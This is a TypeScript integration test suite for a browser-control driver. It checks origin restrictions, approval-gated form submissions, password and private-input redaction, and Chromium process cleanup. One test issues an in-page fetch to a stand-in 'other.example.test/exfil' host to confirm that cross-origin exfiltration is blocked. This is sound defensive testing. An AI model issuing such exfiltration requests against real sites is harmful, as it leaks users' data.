import { createHash, randomUUID } from 'node:crypto';
import { mkdtemp, readdir, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { setTimeout as delay } from 'node:timers/promises';
import { chromium, type Browser } from 'playwright-core';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { BrowserProfileSchema } from '@allrice/contracts';
import { deferred } from '../d-entry/native-entry.fixture.js';
import {
  attachControlledContext,
  startBrowserControlDriver,
  type BrowserDriverOptions,
} from './driver.js';
import * as managedBrowser from '../managed-browser.js';
import { sidebarFrameSender } from './sidebar-socket.js';
import { browserProcessPresent } from './sidebar-recovery.js';
const suite =
  process.env.ALLRICE_RUN_BROWSER_INTEGRATION === '1'
    ? describe.sequential
    : describe.skip;
let browser: Browser;
const origin = 'https://controlled.example.test';
const html = `<!doctype html><title>Synthetic site</title><form id="f" method="post" action="/submit"><input name="username" aria-label="username"><input name="password" type="password" aria-label="password"><button type="submit">Save</button></form>
<input type="file" aria-label="Upload"><a href="/download" download>Download</a><div id="result"></div>
<script>f.addEventListener('submit',async e=>{e.preventDefault();const r=await fetch('/submit',{method:'POST',body:new URLSearchParams(new FormData(f))});document.querySelector('#result').textContent=await r.text()})</script>`;
const hash = (b: Buffer) =>
  'sha256:' + createHash('sha256').update(b).digest('hex');
suite(
  'P21 real isolated Chromium DOM/request interception (synthetic origin, not production DNS)',
  () => {
    const executablePath =
      process.env.ALLRICE_MANAGED_BROWSER_EXECUTABLE ??
      (process.platform === 'darwin'
        ? '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome'
        : chromium.executablePath());

    beforeAll(async () => {
      browser = await chromium.launch({
        executablePath,
        headless: true,
        chromiumSandbox: true,
      });
    }, 30000);
    afterAll(async () => {
      await browser?.close();
    });
    it('starts both production Chromium contexts with Simplified Chinese defaults', async () => {
      const launchChromium = chromium.launch.bind(chromium);
      const browsers: Browser[] = [];
      const launch = vi
        .spyOn(chromium, 'launch')
        .mockImplementation(async (options) => {
          const child = await launchChromium(options);
          browsers.push(child);
          return child;
        });
      const readLocale = () => [
        navigator.language,
        new Intl.DateTimeFormat().resolvedOptions().locale,
      ];
      try {
        const driver = await startBrowserControlDriver({
          profileId: randomUUID(),
          profile: BrowserProfileSchema.parse({
            version: 1,
            origins: [origin],
          }),
          live: true,
          assertCurrent: async () => {},
          requestApproval: async () => ({ complete: async () => {} }),
          requestSent: () => {},
          requestStarted: () => () => {},
        });
        try {
          expect(
            await browsers[0]!.contexts()[0]!.pages()[0]!.evaluate(readLocale),
          ).toEqual(['zh-CN', 'zh-CN']);
        } finally {
          await driver.close();
        }

        // Inspect the real blank document before making any outbound request.
        vi.stubEnv('PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH', executablePath);
        const stop = new AbortController();
        const locale = deferred<string[]>();
        launch.mockImplementationOnce(async (options) => {
          const child = await launchChromium(options);
          browsers.push(child);
          const newContext = child.newContext.bind(child);
          vi.spyOn(child, 'newContext').mockImplementationOnce(
            async (options) => {
              const context = await newContext(options);
              const newPage = context.newPage.bind(context);
              vi.spyOn(context, 'newPage').mockImplementationOnce(async () => {
                const page = await newPage();
                try {
                  locale.resolve(await page.evaluate(readLocale));
                } catch (error) {
                  locale.reject(error);
                } finally {
                  stop.abort();
                }
                return page;
              });
              return context;
            },
          );
          return child;
        });
        await expect(
          managedBrowser.runManagedBrowserTask(
            {
              startUrl: origin,
              allowedDomains: [new URL(origin).hostname],
              signal: stop.signal,
            },
            {
              resolveHostnamePublic: async () => [
                { address: '93.184.216.34', family: 4 },
              ],
            },
          ),
        ).rejects.toMatchObject({ name: 'AbortError' });
        await expect(locale.promise).resolves.toEqual(['zh-CN', 'zh-CN']);
        expect(launch).toHaveBeenCalledTimes(2);
        for (const [options] of launch.mock.calls)
          expect(options?.args).toContain('--lang=zh-CN');
        expect(launch).toHaveBeenNthCalledWith(
          2,
          expect.objectContaining({ executablePath, chromiumSandbox: true }),
        );
      } finally {
        vi.unstubAllEnvs();
        launch.mockRestore();
        await Promise.all(browsers.map((child) => child.close()));
      }
    }, 15_000);

    it('releases the node slot and the temporary Chromium files on idle', async () => {
      const root = await mkdtemp(join(tmpdir(), 'allrice-sidebar-node-test-'));
      function noop() {}
      let onClosed = noop;
      let pid: number | undefined;
      const stopped = new Promise<void>((resolve) => {
        onClosed = resolve;
      });
      vi.stubEnv('TMPDIR', root);
      vi.stubEnv('ALLRICE_BROWSER_NODE_LIMIT', '1');
      const options = {
        profileId: randomUUID(),
        profile: BrowserProfileSchema.parse({ version: 1, origins: [origin] }),
        live: true as const,
        idleTimeoutMs: 250,
        onIdle: noop,
        onClosed: () => onClosed(),
        onChromiumProcess: async (id: number) => {
          pid = id;
        },
        assertCurrent: async () => {},
        requestApproval: async () => ({ complete: async () => {} }),
        requestSent: noop,
        requestStarted: () => noop,
      };
      let driver:
        Awaited<ReturnType<typeof startBrowserControlDriver>> | undefined;
      try {
        const onStarting = vi.fn();
        const executable = vi
          .spyOn(chromium, 'executablePath')
          .mockReturnValue(join(root, 'missing-chromium'));
        try {
          await expect(
            startBrowserControlDriver({ ...options, onStarting }),
          ).rejects.toThrow('BROWSER_EXECUTABLE_MISSING');
          expect(onStarting).not.toHaveBeenCalled();
          expect(await readdir(root)).toEqual([]);
        } finally {
          executable.mockRestore();
        }
        driver = await startBrowserControlDriver(options);
        expect(pid).toBeDefined();
        expect(browserProcessPresent(-pid!)).toBe(true);
        await expect(startBrowserControlDriver(options)).rejects.toThrow(
          'BROWSER_NODE_CAPACITY',
        );
        await stopped;
        await driver.close();
        expect(await readdir(root)).toEqual([]);
        expect(browserProcessPresent(-pid!)).toBe(false);
        const reopened = await startBrowserControlDriver(options);
        await reopened.close();
        expect(await readdir(root)).toEqual([]);
      } finally {
        await driver?.close();
        vi.unstubAllEnvs();
        await rm(root, { recursive: true, force: true });
      }
    });
    it('reopens a live browser at capacity one after a non-live Chromium exits during failed teardown', async () => {
      vi.stubEnv('ALLRICE_BROWSER_NODE_LIMIT', '1');
      vi.stubEnv('ALLRICE_SIDEBAR_BROWSER_ENABLED', '1');
      vi.stubEnv('PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH', executablePath);
      const launch = vi.spyOn(chromium, 'launch');
      const openProxy = managedBrowser.startManagedBrowserPinnedProxy;
      const proxy = vi
        .spyOn(managedBrowser, 'startManagedBrowserPinnedProxy')
        .mockImplementationOnce(async (options) => {
          const opened = await openProxy(options);
          return {
            ...opened,
            async close() {
              await opened.close();
              throw Error('synthetic proxy teardown failure');
            },
          };
        });
      const options = {
        profileId: randomUUID(),
        profile: BrowserProfileSchema.parse({ version: 1, origins: [origin] }),
        live: true as const,
        assertCurrent: async () => {},
        requestApproval: async () => ({ complete: async () => {} }),
        requestSent: () => {},
        requestStarted: () => () => {},
      };
      let first:
        Awaited<ReturnType<typeof startBrowserControlDriver>> | undefined;
      let second: typeof first;
      try {
        const onClosed = vi.fn();
        first = await startBrowserControlDriver({
          ...options,
          live: undefined,
          onClosed,
        });
        const launched = launch.mock.results[0];
        if (launched?.type !== 'return') throw Error('Chromium launch missing');
        const instance: Browser = await launched.value;
        const admin = await instance.newBrowserCDPSession();
        const { processInfo } = await admin.send('SystemInfo.getProcessInfo');
        const group = processInfo.find(({ type }) => type === 'browser')!.id;
        await admin.detach();
        expect(browserProcessPresent(-group)).toBe(true);
        await expect(startBrowserControlDriver(options)).rejects.toThrow(
          'BROWSER_NODE_CAPACITY',
        );
        await expect(first.close()).rejects.toThrow('BROWSER_STOP_UNCONFIRMED');
        expect(browserProcessPresent(-group)).toBe(false);
        expect(onClosed).not.toHaveBeenCalled();
        second = await startBrowserControlDriver(options);
        await second.close();
      } finally {
        await first?.close().catch(() => {});
        await second?.close().catch(() => {});
        proxy.mockRestore();
        launch.mockRestore();
        vi.unstubAllEnvs();
      }
    });
    async function setup(
      overrides: Partial<BrowserDriverOptions> = {},
      document = html,
      owner = browser,
    ) {
      const context = await owner.newContext({
          acceptDownloads: true,
          serviceWorkers: 'block',
        }),
        requests: { method: string; path: string; body: Buffer }[] = [];
      await context.route('**/*', async (route) => {
        const request = route.request(),
          path = new URL(request.url()).pathname;
        requests.push({
          method: request.method(),
          path,
          body: Buffer.from(request.postDataBuffer() ?? Buffer.alloc(0)),
        });
        if (path === '/submit')
          await route.fulfill({
            status: 200,
            contentType: 'text/plain',
            body: 'saved:synthetic',
          });
        else if (path === '/download')
          await route.fulfill({
            status: 200,
            headers: {
              'content-type': 'application/octet-stream',
              'content-disposition': 'attachment; filename="synthetic.txt"',
            },
            body: 'synthetic-download',
          });
        else
          await route.fulfill({
            status: 200,
            contentType: 'text/html',
            body: document,
          });
      });
      // Explicit test context injection covers renderer behavior, never the public pinned proxy.
      const driver = await attachControlledContext(
        context,
        {
          close: async () => {
            await context.close();
          },
        } as Browser,
        {
          profileId: randomUUID(),
          profile: BrowserProfileSchema.parse({
            version: 1,
            origins: [origin],
            allowHumanCredentials: true,
            allowDownloads: true,
            allowUploads: true,
          }),
          assertCurrent: async () => {},
          requestApproval: async () => ({ complete: async () => {} }),
          requestSent: () => {},
          requestStarted: () => () => {},
          ...overrides,
        },
        async () => {},
      );
      return { driver, context, requests };
    }
    it('resizes the real page and its stream together before accepting a new target', async () => {
      const pinned = await chromium.launch({ chromiumSandbox: true });
      try {
        const { driver, context } = await setup(
          {
            assertHuman: async () => {},
          },
          `<button style="position:fixed;bottom:0;right:0" onclick="document.querySelector('output').textContent='hit'">Target</button>
           <button style="position:absolute;left:140px;top:180px;width:16px;height:16px"
             aria-label="Zoom target" onclick="document.querySelector('output').textContent='zoom hit'"></button><output></output>`,
          pinned,
        );
        await driver.perform({ type: 'navigate', url: origin }, null);
        const before = await driver.observeText(1);
        const target = before.elements.find(({ label }) => label === 'Target')!;
        await driver.resizeViewport({ width: 390, height: 780 });
        await expect(
          driver.perform({ type: 'click', elementId: target.id }, before),
        ).rejects.toThrow('BROWSER_OBSERVATION_STALE');
        expect(driver.viewportSize()).toEqual({ width: 390, height: 780 });
        const page = context.pages()[0]!;
        const start = page.screencast.start.bind(page.screencast);
        vi.spyOn(page.screencast, 'start').mockImplementationOnce((options) =>
          start({
            ...options,
            onFrame: (frame) =>
              options?.onFrame?.({
                ...frame,
                data: Buffer.concat([
                  frame.data.subarray(0, 3),
                  Buffer.from([0xff, 0xff]),
                  frame.data.subarray(3),
                ]),
              }),
          }),
        );
        const frame = deferred<{
          data: Buffer;
          viewportWidth: number;
          viewportHeight: number;
        }>();
        await driver.startScreencast(frame.resolve);
        const cast = await frame.promise;
        expect([cast.viewportWidth, cast.viewportHeight]).toEqual([390, 780]);
        expect([...cast.data.subarray(0, 5)]).toEqual([
          0xff, 0xd8, 0xff, 0xff, 0xff,
        ]);
        const pixels = await page.evaluate(async (wire) => {
          const bytes = Uint8Array.from(atob(wire), (unit) =>
            unit.charCodeAt(0),
          );
          const image = await createImageBitmap(
            new Blob([bytes], { type: 'image/jpeg' }),
          );
          try {
            return [image.width, image.height];
          } finally {
            image.close();
          }
        }, cast.data.toString('base64'));
        expect(pixels[0]! * pixels[1]!).toBeLessThanOrEqual(960 * 540);
        expect(pixels[1]! / pixels[0]!).toBeCloseTo(2, 1);
        const box = (await page
          .getByRole('button', { name: 'Target', exact: true })
          .boundingBox())!;
        await driver.input({
          type: 'click',
          x: (box.x + box.width / 2) / 389,
          y: (box.y + box.height / 2) / 779,
        });
        expect(await page.locator('output').textContent()).toBe('hit');
        const fresh = await driver.observeText(1);
        expect(fresh.revision).toBeGreaterThan(before.revision);
        await driver.stopScreencast();
        await driver.input({ type: 'zoom', scale: 1.25 });
        await expect(driver.viewportZoom()).resolves.toBeCloseTo(1.25);
        const point = await page.evaluate(() => {
          const viewport = visualViewport!;
          const rect = document
            .querySelector('[aria-label="Zoom target"]')!
            .getBoundingClientRect();
          return {
            scale: viewport.scale,
            x: (rect.x + rect.width / 2 - viewport.offsetLeft) * viewport.scale,
            y: (rect.y + rect.height / 2 - viewport.offsetTop) * viewport.scale,
          };
        });
        expect(point.scale).toBeCloseTo(1.25);
        await driver.input({
          type: 'click',
          x: point.x / 389,
          y: point.y / 779,
        });
        expect(await page.locator('output').textContent()).toBe('zoom hit');
        await driver.input({ type: 'refresh' });
        await expect(driver.viewportZoom()).resolves.toBe(
          await page.evaluate(() => visualViewport!.scale),
        );
        await driver.close();
      } finally {
        await pinned.close();
      }
    }, 15_000);

    it('streams from the action Page while observations remain text-only', async () => {
      const pinned = await chromium.launch({ chromiumSandbox: true });
      try {
        const { driver, context } = await setup(
          {},
          `
        <title>Synthetic stream</title><button id="change">Change</button>
        <article id="result">Before</article>
        <script>change.onclick=()=>{result.textContent='After';document.body.style.background='lightgray'}</script>
      `,
          pinned,
        );
        const screenshot = vi.spyOn(context.pages()[0]!, 'screenshot');
        const frames: Buffer[] = [];
        await driver.startScreencast(({ data }) => {
          if (frames.length < 200) frames.push(data);
        });
        await driver.perform({ type: 'navigate', url: origin }, null);
        const before = await driver.observeText(1);
        expect(before.text).toContain('Before');
        expect(before.screenshotObjectId).toBeNull();
        await expect.poll(() => frames.length).toBeGreaterThan(0);
        const frameCount = frames.length;
        expect([...frames[0]!.subarray(0, 2)]).toEqual([0xff, 0xd8]);
        await driver.perform({ type: 'click', elementId: 'e1' }, before);
        const after = await driver.observeText(1);
        expect(after.text).toContain('After');
        expect(screenshot).not.toHaveBeenCalled();
        await expect.poll(() => frames.length).toBeGreaterThan(frameCount);
        await driver.stopScreencast();
        const stoppedCount = frames.length;
        await context.pages()[0]!.evaluate(() => {
          document.body.style.background = 'white';
        });
        expect((await driver.observe(1)).screenshot.length).toBeGreaterThan(0);
        expect(screenshot).toHaveBeenCalledOnce();
        expect(frames).toHaveLength(stoppedCount);
      } finally {
        await pinned.close();
      }
    });

    it('joins a real login submission and observes only fresh redacted text after private IME input', async () => {
      const pinned = await chromium.launch({ chromiumSandbox: true });
      try {
        let human = false;
        let fence = 1;
        const { driver, context, requests } = await setup(
          {
            assertHuman: async () => {
              if (!human) throw Error('HUMAN_REQUIRED');
            },
            assertModelObservation: (requested) => {
              if (human || requested !== fence) throw Error('CONTROL_CHANGED');
            },
            requestApproval: async () => {
              throw Error('READ_ONLY');
            },
          },
          `<!doctype html><meta charset="utf-8"><title>Protected studies</title>
          <form action="/submit" method="post"><input name="username"><input name="password" type="password">
          <button type="submit">Sign in</button></form>`,
          pinned,
        );
        const page = context.pages()[0]!;
        const screenshot = vi.spyOn(page, 'screenshot');
        await driver.perform({ type: 'navigate', url: origin }, null);
        await expect(driver.observeText(fence)).rejects.toThrow(
          'BROWSER_LOGIN_REQUIRED',
        );
        human = true;
        fence++;
        await expect(driver.observeText(fence)).rejects.toThrow(
          'CONTROL_CHANGED',
        );
        await expect(driver.observe(fence)).rejects.toThrow(
          'BROWSER_LIVE_PNG_DISABLED',
        );
        const viewport = page.viewportSize()!;
        const click = async (selector: string) => {
          const box = (await page.locator(selector).boundingBox())!;
          await driver.input({
            type: 'click',
            x: (box.x + box.width / 2) / (viewport.width - 1),
            y: (box.y + box.height / 2) / (viewport.height - 1),
          });
        };
        await click('[name=username]');
        await driver.input({ type: 'composition', text: 'ni' });
        await driver.input({ type: 'composition', text: 'nihao' });
        await expect
          .poll(() => page.locator('[name=username]').inputValue())
          .toBe('nihao');
        await driver.input({ type: 'commit', text: '你好' });
        await driver.input({ type: 'text', text: ' AllRice' });
        expect(await page.locator('[name=username]').inputValue()).toBe(
          '你好 AllRice',
        );
        expect(
          await page.evaluate(
            () => (document.activeElement as HTMLInputElement).name,
          ),
        ).toBe('username');
        await click('[name=password]');
        await driver.input({ type: 'text', text: 'o' });
        await driver.input({ type: 'text', text: '.synthetic-secret-502x' });
        await driver.input({ type: 'key', key: 'Backspace' });
        expect(driver.siteOrigin()).toBe(origin);
        expect(driver.address()).toBe(origin);
        expect(await page.locator('[name=password]').inputValue()).toBe(
          'o.synthetic-secret-502',
        );
        await click('button');
        await page.waitForURL(origin + '/submit');
        const writes = requests.filter((request) => request.method === 'POST');
        expect(writes).toHaveLength(1);
        expect(
          new URLSearchParams(writes[0]!.body.toString()).get('username'),
        ).toBe('你好 AllRice');
        await page.evaluate(() => {
          document.body.textContent += ' · o.synthetic-secret-502';
          document.title = ' '.repeat(198) + 'o.synthetic-secret-502';
          history.replaceState(null, '', '/private/o.synthetic-secret-502');
        });
        human = false;
        fence++;
        await expect(driver.observeText(fence - 1)).rejects.toThrow(
          'CONTROL_CHANGED',
        );
        const fresh = await driver.observeText(fence);
        expect(fresh.text).toContain('saved:synthetic');
        expect(fresh.url).toBe(origin);
        expect(fresh.title).not.toContain('o.');
        expect(JSON.stringify(fresh)).not.toContain('o.synthetic-secret-502');
        expect(fresh.screenshotObjectId).toBeNull();
        expect(screenshot).not.toHaveBeenCalled();
        await driver.close();
      } finally {
        await pinned.close();
      }
    });

    it('keeps long private edits redacted and refuses a truly oversized return', async () => {
      let human = true;
      const { driver, context } = await setup(
        {
          assertHuman: async () => {
            if (!human) throw Error('HUMAN_REQUIRED');
          },
          assertModelObservation: () => {
            if (human) throw Error('CONTROL_CHANGED');
          },
        },
        '<meta charset="utf-8"><title>Public article</title><input id="typed" value=" · preset"><input id="pasted"><output></output>',
      );
      try {
        const page = context.pages()[0]!;
        await driver.perform({ type: 'navigate', url: origin }, null);
        const field = page.locator('#typed');
        await field.focus();
        await field.evaluate((node) =>
          (node as HTMLInputElement).setSelectionRange(0, 0),
        );
        const typed = 'draft text with private details '.repeat(5);
        const typedValue = typed + ' · preset';
        const pasted = 'private pasted data '.repeat(8);
        for (const character of typed)
          await driver.input({ type: 'text', text: character });
        await driver.input({ type: 'key', key: 'Tab' });
        await driver.input({ type: 'text', text: pasted });
        expect(await field.inputValue()).toBe(typedValue);
        expect(await page.locator('#pasted').inputValue()).toBe(pasted);
        await page.locator('output').evaluate(
          (output, values) => {
            output.textContent = 'Published result · ' + values.join(' · ');
          },
          [typedValue, pasted],
        );
        await expect(driver.prepareForReturn()).resolves.toBeUndefined();
        human = false;
        const observation = await driver.observeText(2);
        expect(observation.text).toContain('Published result');
        expect(observation.text).not.toContain(typed);
        expect(observation.text).not.toContain(pasted);

        human = true;
        for (let chunk = 0; chunk < 9; chunk++)
          await driver.input({ type: 'text', text: 'z'.repeat(512) });
        await expect(driver.prepareForReturn()).rejects.toThrow(
          'BROWSER_PRIVATE_INPUT_LIMIT',
        );
        expect(page.isClosed()).toBe(false);
      } finally {
        await driver.close();
      }
    }, 30000);

    it('redacts earlier values that the page retains after equal and longer rewrites', async () => {
      let human = true;
      const { driver, context } = await setup(
        {
          assertHuman: async () => {
            if (!human) throw Error('HUMAN_REQUIRED');
          },
          assertModelObservation: () => {
            if (human) throw Error('CONTROL_CHANGED');
          },
        },
        '<title>Public article</title><input><output>Search history </output>',
      );
      try {
        const page = context.pages()[0]!;
        await driver.perform({ type: 'navigate', url: origin }, null);
        const field = page.locator('input');
        await field.focus();
        await field.evaluate((node) => {
          const field = node as HTMLInputElement;
          field.addEventListener('input', () => {
            if (field.value.length >= 8)
              document.querySelector('output')!.append(field.value + ' ');
          });
        });
        await driver.input({ type: 'text', text: 'case-741' });
        await driver.input({ type: 'key', key: 'Backspace' });
        await driver.input({ type: 'text', text: '2' });
        await driver.input({ type: 'key', key: 'Backspace' });
        await driver.input({ type: 'text', text: '3-extended' });
        const values = ['case-741', 'case-742', 'case-743-extended'];
        const rendered = await page.locator('output').textContent();
        for (const value of values) expect(rendered).toContain(value);
        await driver.prepareForReturn();
        human = false;
        const fresh = await driver.observeText(2);
        expect(fresh.text).toContain('Search history');
        for (const value of values) expect(fresh.text).not.toContain(value);
      } finally {
        await driver.close();
      }
    });

    it.each(['reject', 'close-before-late-approval'] as const)(
      'actual Chromium form navigation retains ownership and sends zero writes on %s',
      async (outcome) => {
        let entered!: () => void, release!: () => void;
        const waiting = new Promise<void>((r) => {
          entered = r;
        });
        const approval = new Promise<void>((r) => {
          release = r;
        });
        const completions: boolean[] = [];
        let sent = 0;
        const f = await setup(
          {
            requestSent: () => {
              sent++;
            },
            requestApproval: async () => {
              entered();
              await approval;
              if (outcome === 'reject') throw Error('APPROVAL_REJECTED');
              return {
                complete: async (confirmed) => {
                  completions.push(confirmed);
                },
              };
            },
          },
          '<!doctype html><title>Form</title><form method="post" action="/submit"><button>Submit</button></form>',
        );
        let returned = false;
        let clicking: Promise<unknown> | undefined;
        try {
          await f.driver.perform({ type: 'navigate', url: origin + '/' }, null);
          const { observation } = await f.driver.observe(1);
          clicking = f.driver
            .perform(
              { type: 'click', elementId: observation.elements[0]!.id },
              observation,
            )
            .finally(() => {
              returned = true;
            });
          void clicking.catch(() => undefined);
          await waiting;
          expect(returned).toBe(false);
          expect(f.requests.filter((r) => r.method === 'POST')).toEqual([]);
          if (outcome === 'close-before-late-approval') await f.driver.close();
          release();
          await clicking.catch(() => undefined);
          if (outcome === 'close-before-late-approval') {
            for (let i = 0; i < 40 && !completions.length; i++) await delay(25);
            expect(completions).toEqual([false]);
          }
          expect(sent).toBe(0);
          expect(f.requests.filter((r) => r.method === 'POST')).toEqual([]);
        } finally {
          release();
          await f.driver.close();
          await clicking?.catch(() => undefined);
        }
      },
      15000,
    );
    it('real fill/click cannot send form POST until exact request approval; passwords never appear in observation', async () => {
      let allow!: () => void;
      const pending = new Promise<void>((r) => {
          allow = r;
        }),
        effects: unknown[] = [];
      let finished = false;
      const f = await setup({
        requestApproval: async (effect) => {
          effects.push(effect);
          await pending;
          return {
            complete: async (confirmed) => {
              finished = confirmed;
            },
          };
        },
      });
      try {
        await f.driver.perform({ type: 'navigate', url: origin + '/' }, null);
        let o = (await f.driver.observe(1)).observation;
        const password = o.elements.find((e) => e.sensitive)!;
        await expect(
          f.driver.perform(
            { type: 'fill', elementId: password.id, value: 'forbidden' },
            o,
          ),
        ).rejects.toThrow('BROWSER_SENSITIVE_INPUT_DENIED');
        const bytes = Buffer.from('SyntheticPrivateValue');
        await f.driver.perform(
          {
            type: 'sensitive_fill',
            elementId: password.id,
            inputId: randomUUID(),
          },
          o,
          bytes,
        );
        expect(bytes.every((v) => v === 0)).toBe(true);
        o = (await f.driver.observe(1)).observation;
        expect(JSON.stringify(o)).not.toContain('SyntheticPrivateValue');
        await f.driver.perform(
          {
            type: 'click',
            elementId: o.elements.find((e) => e.tag === 'button')!.id,
          },
          o,
        );
        for (let i = 0; i < 40 && !effects.length; i++) await delay(25);
        expect(effects).toHaveLength(1);
        expect(f.requests.some((r) => r.method === 'POST')).toBe(false);
        expect(effects[0]).toMatchObject({
          url: origin + '/submit',
          method: 'POST',
          urlDigest: hash(Buffer.from(origin + '/submit')),
          bodyDigest: hash(
            Buffer.from('username=&password=SyntheticPrivateValue'),
          ),
          bodyBytes: Buffer.byteLength(
            'username=&password=SyntheticPrivateValue',
          ),
        });
        expect(JSON.stringify(effects)).not.toContain('SyntheticPrivateValue');
        allow();
        for (let i = 0; i < 80 && !finished; i++) await delay(25);
        expect(finished).toBe(true);
        expect(f.requests.filter((r) => r.method === 'POST')).toHaveLength(1);
        expect(f.requests.find((r) => r.method === 'POST')!.body).toEqual(
          Buffer.from('username=&password=SyntheticPrivateValue'),
        );
        expect((await f.driver.observe(1)).observation.text).toContain(
          'saved:synthetic',
        );
      } finally {
        allow();
        await f.driver.close();
      }
    }, 30000);
    it('changed DOM/link, stale observation and different profile elements never execute', async () => {
      const f = await setup();
      try {
        await f.driver.perform({ type: 'navigate', url: origin + '/' }, null);
        const o = (await f.driver.observe(1)).observation;
        const link = o.elements.find((e) => e.tag === 'a')!;
        await f.context
          .pages()[0]!
          .evaluate(() =>
            document.querySelector('a')!.setAttribute('href', '/changed'),
          );
        await expect(
          f.driver.perform({ type: 'click', elementId: link.id }, o),
        ).rejects.toThrow('BROWSER_PAGE_CHANGED');
        await expect(
          f.driver.perform(
            { type: 'click', elementId: link.id },
            { ...o, id: randomUUID() },
          ),
        ).rejects.toThrow('BROWSER_OBSERVATION_STALE');
        expect(f.requests.filter((r) => r.path === '/changed')).toHaveLength(0);
      } finally {
        await f.driver.close();
      }
    }, 30000);
    it('cross-origin subresource and navigation are blocked; revocation denies next request/input', async () => {
      let revoked = false;
      const f = await setup({
        assertCurrent: async () => {
          if (revoked) throw Error('REVOKED');
        },
      });
      try {
        await f.driver.perform({ type: 'navigate', url: origin + '/' }, null);
        const response = await f.context.pages()[0]!.evaluate(async () => {
          try {
            await fetch('https://other.example.test/exfil');
            return 'sent';
          } catch {
            return 'blocked';
          }
        });
        expect(response).toBe('blocked');
        expect(f.requests.some((r) => r.path === '/exfil')).toBe(false);
        await expect(
          f.driver.perform(
            { type: 'navigate', url: 'https://other.example.test/' },
            null,
          ),
        ).rejects.toThrow('BROWSER_ORIGIN_DENIED');
        const o = (await f.driver.observe(1)).observation;
        revoked = true;
        await expect(
          f.driver.perform(
            {
              type: 'click',
              elementId: o.elements.find((e) => e.tag === 'button')!.id,
            },
            o,
          ),
        ).rejects.toThrow('REVOKED');
      } finally {
        await f.driver.close();
      }
    }, 30000);
    it('real file input upload uses bounded checked bytes, never a model-supplied local path', async () => {
      const f = await setup();
      try {
        await f.driver.perform({ type: 'navigate', url: origin + '/' }, null);
        const o = (await f.driver.observe(1)).observation;
        const bytes = Buffer.from('synthetic-upload'),
          file = o.elements.find((e) => e.inputType === 'file')!;
        await f.driver.perform(
          {
            type: 'upload',
            elementId: file.id,
            objectId: randomUUID(),
            checksum: hash(bytes),
            fileName: 'fixture.txt',
          },
          o,
          bytes,
        );
        expect(
          await f.context
            .pages()[0]!
            .locator('input[type=file]')
            .evaluate((el) => (el as HTMLInputElement).files?.[0]?.name),
        ).toBe('fixture.txt');
        // Downloads require the actual HTTPS transport: covered by driver.production.integration.
      } finally {
        await f.driver.close();
      }
    }, 30000);
  },
);

it('drops superseded JPEGs under backpressure and discards the pending frame on revoke', async () => {
  vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout', 'performance'] });
  let valid = true;
  const sent: Buffer[] = [];
  const peer = {
    readyState: 1,
    bufferedAmount: 7,
    send: (packet: Buffer) => {
      sent.push(packet);
    },
  };
  let viewportRevision = 1;
  const flow = sidebarFrameSender(
    peer,
    3,
    (revision) => valid && revision === viewportRevision,
  );
  const frame = (id: number) => ({
    data: Buffer.from([0xff, 0xd8, id]),
    timestamp: id,
    viewportWidth: 1,
    viewportHeight: 1,
  });
  try {
    flow.offer(frame(1), 1);
    await vi.advanceTimersByTimeAsync(100);
    expect(sent).toHaveLength(0);
    for (const id of [2, 3, 4]) flow.offer(frame(id), 1);
    peer.bufferedAmount = 0;
    await vi.advanceTimersByTimeAsync(60);
    expect(sent).toEqual([
      Buffer.from([0, 0, 0, 3, 0, 0, 0, 1, 0xff, 0xd8, 4]),
    ]);
    flow.offer(frame(5), 1);
    viewportRevision = 2;
    await vi.advanceTimersByTimeAsync(60);
    expect(sent).toHaveLength(1);
    flow.offer(frame(6), 2);
    await vi.advanceTimersByTimeAsync(60);
    expect(sent.at(-1)?.readUInt32BE(4)).toBe(2);
    flow.offer(frame(7), 2);
    valid = false;
    await vi.advanceTimersByTimeAsync(60);
    expect(sent).toHaveLength(2);
  } finally {
    flow.close();
    vi.useRealTimers();
  }
});
